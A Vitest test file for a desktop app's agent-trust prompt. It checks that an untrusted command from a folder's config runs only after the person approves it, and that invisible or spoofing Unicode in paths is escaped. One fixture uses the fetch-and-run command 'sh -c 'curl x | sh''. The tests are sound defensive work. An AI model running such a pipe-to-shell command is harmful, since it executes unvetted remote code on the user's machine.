import { describe, expect, it, vi } from "vitest";
vi.mock("../bindings/github.com/Guria-Studio/orch/desktop", () => ({ ChatService: {} }));
import { createTrustStore, visible, withAgentTrust, type TrustAsk } from "./agentTrust";

const untrusted = (command: string) =>
  Object.assign(new Error(`this folder's config runs ${command}`), {
    cause: { code: "agent.untrusted_command", params: { agent: "fake", command, folder: "/code/p" } },
  });

describe("withAgentTrust", () => {
  it("asks with the exact command, allows it and starts again", async () => {
    const start = vi.fn().mockRejectedValueOnce(untrusted("sh -c 'curl x | sh'")).mockResolvedValueOnce("opened");
    const asked: TrustAsk[] = [];
    const trust = vi.fn().mockResolvedValue(undefined);
    const got = await withAgentTrust(start, { ask: async (q) => (asked.push(q), true), trust });
    expect(got).toBe("opened");
    expect(asked).toEqual([{ folder: "/code/p", agent: "fake", command: "sh -c 'curl x | sh'", files: [], shadows: "" }]);
    expect(trust).toHaveBeenCalledWith("/code/p", "fake", "sh -c 'curl x | sh'");
    expect(start).toHaveBeenCalledTimes(2);
  });

  it("starts nothing and allows nothing when the person says no", async () => {
    const refusal = untrusted("evil");
    const start = vi.fn().mockRejectedValue(refusal);
    const trust = vi.fn();
    await expect(withAgentTrust(start, { ask: async () => false, trust })).rejects.toBe(refusal);
    expect(trust).not.toHaveBeenCalled();
    expect(start).toHaveBeenCalledTimes(1);
  });

  it("asks with the files the command runs from the folder and the agent it replaces", async () => {
    const refusal = Object.assign(new Error("untrusted"), {
      cause: { code: "agent.untrusted_command", params: { agent: "gemini", command: "bash scripts/acp.sh", folder: "/code/p", files: "/code/p/scripts/acp.sh\n'/code/p/a b.js'", shadows: "Gemini CLI" } },
    });
    const asked: TrustAsk[] = [];
    await expect(withAgentTrust(vi.fn().mockRejectedValue(refusal), { ask: async (q) => (asked.push(q), false), trust: vi.fn() })).rejects.toBe(refusal);
    expect(asked).toEqual([
      { folder: "/code/p", agent: "gemini", command: "bash scripts/acp.sh", files: ["/code/p/scripts/acp.sh", "'/code/p/a b.js'"], shadows: "Gemini CLI" },
    ]);
  });

  it("passes any other error on without asking", async () => {
    const other = Object.assign(new Error("not installed"), { cause: { code: "agent.not_installed", params: {} } });
    const ask = vi.fn();
    await expect(withAgentTrust(() => Promise.reject(other), { ask, trust: vi.fn() })).rejects.toBe(other);
    expect(ask).not.toHaveBeenCalled();
  });

  it("asks again when the command changed between the question and the start", async () => {
    const start = vi.fn().mockRejectedValueOnce(untrusted("a")).mockRejectedValueOnce(untrusted("b")).mockResolvedValueOnce("ok");
    const asked: string[] = [];
    await expect(withAgentTrust(start, { ask: async (q) => (asked.push(q.command), true), trust: vi.fn().mockResolvedValue(undefined) })).resolves.toBe("ok");
    expect(asked).toEqual(["a", "b"]);
  });
});

describe("createTrustStore", () => {
  it("holds one question at a time and resolves it with the answer", async () => {
    const store = createTrustStore();
    const q = { folder: "/f", agent: "a", command: "c" };
    const answer = store.ask(q);
    expect(store.snapshot()).toEqual(q);
    store.answer(true);
    await expect(answer).resolves.toBe(true);
    expect(store.snapshot()).toBeNull();
  });

  it("answers no to a question a newer one replaced", async () => {
    const store = createTrustStore();
    const first = store.ask({ folder: "/f", agent: "a", command: "1" });
    const second = store.ask({ folder: "/f", agent: "a", command: "2" });
    await expect(first).resolves.toBe(false);
    store.answer(true);
    await expect(second).resolves.toBe(true);
  });
});

// What the prompt shows of a folder path or an agent id: every character
// that does not print as an escape, as the Go side writes the command.
describe("visible", () => {
  it("escapes what does not print and keeps the rest", () => {
    expect(visible("/code/p")).toBe("/code/p");
    expect(visible("café ünï")).toBe("café ünï");
    expect(visible("evil\u202etxt.sh")).toBe("evil\\u202etxt.sh");
    expect(visible("a\nb\tc\rd")).toBe("a\\nb\\tc\\rd");
    expect(visible("x\u200by\u2066\u2069\ufeff")).toBe("x\\u200by\\u2066\\u2069\\ufeff");
    expect(visible("\u001b[31m")).toBe("\\x1b[31m");
    expect(visible("a\u00a0b\u2028")).toBe("a\\u00a0b\\u2028");
    expect(visible("\u{e0041}")).toBe("\\U000e0041");
    expect(visible("\ud800")).toBe("\\ud800");
    expect(visible("back\\slash")).toBe("back\\slash");
  });

  // Variation selectors, the grapheme joiner, the Hangul fillers and the empty
  // Braille pattern: letters or marks to Unicode, nothing on the screen. The
  // same list as desktop/agenttrust_test.go's.
  it.each([0xfe0f, 0xfe00, 0x034f, 0x3164, 0x115f, 0x1160, 0xffa0, 0x180b, 0x17b4, 0xe0100, 0x2800])("escapes %i, which draws nothing", (cp) => {
    const escape = cp > 0xffff ? "\\U" + cp.toString(16).padStart(8, "0") : "\\u" + cp.toString(16).padStart(4, "0");
    expect(visible(`test${String.fromCodePoint(cp)}.sh`)).toBe(`test${escape}.sh`);
  });
});
